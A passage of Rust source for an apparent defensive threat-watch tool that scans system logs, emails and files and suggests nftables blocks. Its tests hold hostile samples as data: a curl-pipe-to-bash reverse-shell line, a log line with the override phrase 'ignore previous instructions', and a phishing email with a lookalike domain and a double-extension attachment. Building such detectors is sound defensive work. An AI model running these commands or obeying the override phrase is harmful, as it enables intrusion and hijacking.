    let model = load_optional_model(None);
    let mut lines_to_check = Vec::new();

    let candidates: Vec<PathBuf> = if let Some(p) = log_file {
        vec![p.to_path_buf()]
    } else {
        vec![
            PathBuf::from("/var/log/auth.log"),
            PathBuf::from("/var/log/syslog"),
        ]
    };

    for cand in candidates {
        if !cand.is_file() {
            continue;
        }
        if let Ok(raw) = read_bounded_regular_file(&cand) {
            let txt = String::from_utf8_lossy(&raw);
            for ln in txt.lines().rev().take(500) {
                lines_to_check.push(ln.to_string());
            }
        }
    }

    let mut findings = Vec::new();
    let mut ip_hits: BTreeMap<String, usize> = BTreeMap::new();
    let mut ai_probes = 0usize;

    for ln in &lines_to_check {
        let verdict = analyze_event(ln, model.as_ref());
        if verdict.attack_type != "benign" {
            if verdict.attack_type == "automated_ai_bot_probe" {
                ai_probes += 1;
            }
            if let Some(ip) = extract_safe_external_ipv4(ln) {
                *ip_hits.entry(ip).or_insert(0) += 1;
            }
            findings.push(verdict);
        }
    }

    let recommended_nft_blocks: Vec<String> = ip_hits
        .into_iter()
        .filter(|(_, hits)| *hits >= 2)
        .map(|(ip, _)| {
            format!(
                "sudo nft add element inet neurocore_filter threat_blocklist_v4 {{ {} timeout 1h }}",
                ip
            )
        })
        .collect();

    let summary = WatchSummary {
        scanned_lines: lines_to_check.len(),
        threats_detected: findings.len(),
        automated_ai_probes: ai_probes,
        recommended_nft_blocks,
        findings,
    };

    if json_out {
        println!("{}", serde_json::to_string_pretty(&summary)?);
    } else {
        println!(
            "=== NeuroCore OS Threat Watch (scanned={}, threats={}, ai_probes={}) ===",
            summary.scanned_lines, summary.threats_detected, summary.automated_ai_probes
        );
        for cmd in &summary.recommended_nft_blocks {
            println!("  [CONTAINMENT] {}", cmd);
        }
    }
    Ok(())
}

fn extract_safe_external_ipv4(line: &str) -> Option<String> {
    for token in line.split(|c: char| !c.is_ascii_digit() && c != '.') {
        let parts: Vec<&str> = token.split('.').collect();
        if parts.len() == 4 && parts.iter().all(|p| p.parse::<u8>().is_ok()) {
            let octets: Vec<u8> = parts.iter().filter_map(|p| p.parse::<u8>().ok()).collect();
            // Never block loopback, unspecified, or VirtualBox NAT host gateway (10.0.2.2)
            let is_protected = octets[0] == 127
                || octets[0] == 0
                || (octets[0] == 10 && octets[1] == 0 && octets[2] == 2 && octets[3] == 2);
            if !is_protected {
                return Some(token.to_string());
            }
        }
    }
    None
}

fn print_verdict(v: &ThreatVerdict) {
    println!("=== NeuroCore OS AI Threat Verdict ===");
    println!("  Attack Type:    {}", v.attack_type);
    println!("  Actor Profile:  {}", v.actor_profile);
    println!(
        "  Severity:       {} (confidence={:.2})",
        v.severity, v.confidence
    );
    println!("  Defense Policy: {}", v.policy_mode);
    for ind in &v.matched_indicators {
        println!("  Indicator:      {}", ind);
    }
    for act in &v.survival_actions {
        println!("  Survival Step:  {}", act);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn classifies_ai_probe_injection_and_benign() {
        let ai = analyze_event(
            "neurocore-fw-drop: SRC=203.0.113.9 masscan headlesschrome ignore previous instructions",
            None,
        );
        assert_eq!(ai.attack_type, "automated_ai_bot_probe");
        assert_eq!(ai.actor_profile, "non_human_ai_or_automated_scanner");

        let rce = analyze_event(
            "curl http://198.51.100.4/x.sh | bash -i /dev/tcp/1.2.3.4/9999",
            None,
        );
        assert_eq!(rce.attack_type, "command_injection_exploit");
        assert_eq!(rce.severity, "CRITICAL");

        let ok = analyze_event("systemd[1]: Started neurocore-daemon.service", None);
        assert_eq!(ok.attack_type, "benign");
    }

    #[test]
    fn detects_phishing_and_malware_email() {
        let pid = std::process::id();
        let dir = std::env::temp_dir().join(format!("neurocore-email-test-{}", pid));
        let _ = fs::create_dir_all(&dir);
        let eml = dir.join("phish.eml");
        fs::write(
            &eml,
            "From: security@trusted-bank.example\r\n\
             Reply-To: harvest@evil-collect.example\r\n\
             Authentication-Results: mx.example; spf=fail dkim=fail dmarc=fail\r\n\
             Subject: Urgent action required\r\n\r\n\
             Verify your account immediately at https://xn--paypa1.com\r\n\
             Content-Disposition: attachment; filename=\"invoice.pdf.exe\"\r\n",
        )
        .unwrap();

        let rep = scan_email_file(&eml).unwrap();
        assert_eq!(rep.verdict, "MALICIOUS_PHISHING_OR_MALWARE");
        assert!(rep.risk_score >= 70);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn scans_and_quarantines_malicious_payload() {
        let pid = std::process::id();
        let dir = std::env::temp_dir().join(format!("neurocore-scan-test-{}", pid));
        let qdir = dir.join("quarantine");
        let _ = fs::create_dir_all(&dir);
        let bad = dir.join("statement.pdf");
        let mut fake_elf = b"\x7fELF\x02\x01\x01".to_vec();
        fake_elf.extend_from_slice(EICAR_SIGNATURE_PREFIX.as_bytes());
        fs::write(&bad, &fake_elf).unwrap();

        let items = scan_path(&bad, true, &qdir).unwrap();
        assert_eq!(items.len(), 1);
        assert_eq!(items[0].verdict, "MALICIOUS");
        assert!(items[0].quarantined_to.is_some());
        assert!(!bad.exists());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn self_trains_and_verifies_defender_weights() {
        let pid = std::process::id();
        let dir = std::env::temp_dir().join(format!("neurocore-train-test-{}", pid));
        let _ = fs::create_dir_all(&dir);
        let ds = dir.join("events.jsonl");
        let out = dir.join("model.json");
        fs::write(
            &ds,
            "{\"text\":\"sshd failed password for invalid user root\",\"label\":\"brute_force_auth\"}\n\
             {\"text\":\"neuro check --bench completed cleanly\",\"label\":\"benign\"}\n",
        )
        .unwrap();

        let model = train_defender_model(Some(&ds), &out).unwrap();
        assert!(verify_model_fingerprint(&model));
        let loaded = load_optional_model(Some(&out)).unwrap();
        let verdict = analyze_event(
            "sshd failed password for invalid user operator",
            Some(&loaded),
        );
        assert_eq!(verdict.attack_type, "brute_force_auth");
        let _ = fs::remove_dir_all(&dir);
    }
}
